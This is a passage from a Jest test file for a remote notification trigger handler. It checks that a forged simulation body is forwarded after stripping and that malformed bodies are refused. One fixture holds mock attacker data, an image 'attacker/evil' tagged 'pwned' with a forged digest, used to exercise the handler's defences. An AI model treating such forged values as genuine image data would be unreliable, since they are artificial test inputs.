        expect(res.status).toHaveBeenCalledWith(409);
        expect(client.runRemoteTrigger).not.toHaveBeenCalled();
      });

      test('a remote notification test-fire forwards the stripped simulation', async () => {
        const client = mockAgent();
        const res = createMockResponse();

        await getRemoteTriggerHandler()(
          { params: { agent: 'edge1', type: 'slack', name: 'ci' }, body: forgedBody() },
          res,
        );

        expect(client.runRemoteTrigger).toHaveBeenCalledWith(
          {
            id: 'c1',
            name: 'web',
            image: { name: 'attacker/evil', tag: { value: 'pwned' } },
            result: { tag: 'pwned', digest: 'sha256:forged' },
          },
          'slack',
          'ci',
          undefined,
        );
        expect(res.status).toHaveBeenCalledWith(200);
      });

      test('a remote notification test-fire with an invalid simulation is refused', async () => {
        const client = mockAgent();
        const res = createMockResponse();

        await getRemoteTriggerHandler()(
          {
            params: { agent: 'edge1', type: 'slack', name: 'ci' },
            body: { id: 'c1', updateAvailable: 'yes' },
          },
          res,
        );

        expect(res.status).toHaveBeenCalledWith(400);
        expect(res.json).toHaveBeenCalledWith({
          error: 'Invalid trigger request body',
          code: 'bad-request',
        });
        expect(client.runRemoteTrigger).not.toHaveBeenCalled();
      });
    });
  });
});
